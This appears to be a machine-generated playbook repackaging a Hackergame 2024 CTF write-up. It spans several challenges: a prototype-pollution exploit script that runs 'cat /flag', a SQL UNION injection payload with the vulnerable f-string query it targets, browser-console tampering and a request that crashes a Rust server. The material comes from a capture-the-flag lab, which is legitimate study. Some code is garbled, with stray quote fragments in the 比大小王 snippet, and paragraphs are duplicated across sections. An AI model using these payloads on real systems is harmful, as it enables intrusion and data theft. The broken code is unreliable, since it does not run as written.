# Ethan's Write-Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-02855B666C620550`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/7086cmd/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/7086cmd/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

签到题应该算是简单的。打开控制台，看到是 inputs-container 组件，于是 querySelectorAll('*') 一下，就差不多了。 然后就「等不及了，马上启动！」

## Concept

签到题应该算是简单的。打开控制台，看到是 inputs-container 组件，于是 querySelectorAll('*') 一下，就差不多了。 然后就「等不及了，马上启动！」

## Objective

Reproduce the documented solution for Ethan's Write-Up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到
- 比大小王
- Node.js is Web Scale
- Node.js is Web Scale (command 2)

## Tools

python

## Phases

### analysis: 签到

签到题应该算是简单的。打开控制台，看到是 inputs-container 组件，于是 querySelectorAll('*') 一下，就差不多了。 然后就「等不及了，马上启动！」

```js
document.getElementById('inputs-container').querySelectorAll('*').forEach(x => x.value = x.placeholder.includes(':') ? x.placeholder.split(': ')[1] : x.placeholder.split('：')[1])
```

### analysis: 比大小王

发现 state 全局变量，本来篡改 score1 以为可以了，结果「非法提交」。 于是只能当人机了： 可是还是让小孩哥写了几道题……

```js
state.inputs = state.values.filter((_, idx) => idx !== 99).map(x => x[0] ')
state.score1 = 99
chooseAnswer(state.values[99][0] ')
```

### analysis: Node.js is Web Scale

目标是执行 cat /flag 命令，因此简单看一下。直接 proto.evil 就可以了。 然后简单的 execulate 一下，即可。懒得手写代码，让 Claude 写一下：

Documented artifact:
POST /set
Content-Type: application/json

{
    "key": "__proto__.evil",
    "value": "cat /flag" 
}

### analysis: Node.js is Web Scale (command 2)

目标是执行 cat /flag 命令，因此简单看一下。直接 proto.evil 就可以了。 然后简单的 execulate 一下，即可。懒得手写代码，让 Claude 写一下：

```js
async function pollute(cmd) {
    const res = await fetch('/set', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            key: '__proto__.evil',
            value: cmd
        })
    });
    return await res.text();
}

async function execute() {
    const res = await fetch('/execute?cmd=evil');
    return await res.text();
}

async function check() {
    const res = await fetch('/get?key=__proto__');
    return await res.text();
}

// One-liner exploit function
async function pwn(cmd) {
    console.log('[+] Polluting with command:', cmd);
    await pollute(cmd);
    console.log('[+] Checking pollution:');
    console.log(await check());
    console.log('[+] Executing:');
    console.log(await execute());
}

pwn('cat /flag')
```

### analysis: PaoluGPT

典型的数据库注入题目。 用 f-string 于 SQL 也是逆天。

```python
@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

### analysis: 千里挑一

然后翻到页底就找到了

Documented artifact:
' UNION SELECT title, contents FROM messages WHERE contents LIKE '%flag%' --

### analysis: 只要不停下 HTTP 服务，响应就会不断延伸

作为一个 Rustacean，自然看到最容易 panic 的不是 unwrap，而是： 这下就 panic 了！

```rust
let your_string = "😅"
println!("{}", your_string[1..])
```

### analysis: 只要不停下 HTTP 服务，响应就会不断延伸 (command 2)

作为一个 Rustacean，自然看到最容易 panic 的不是 unwrap，而是： 这下就 panic 了！

Documented artifact:
GET 😅 HTTP/1.1

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/7086cmd/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/7086cmd/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
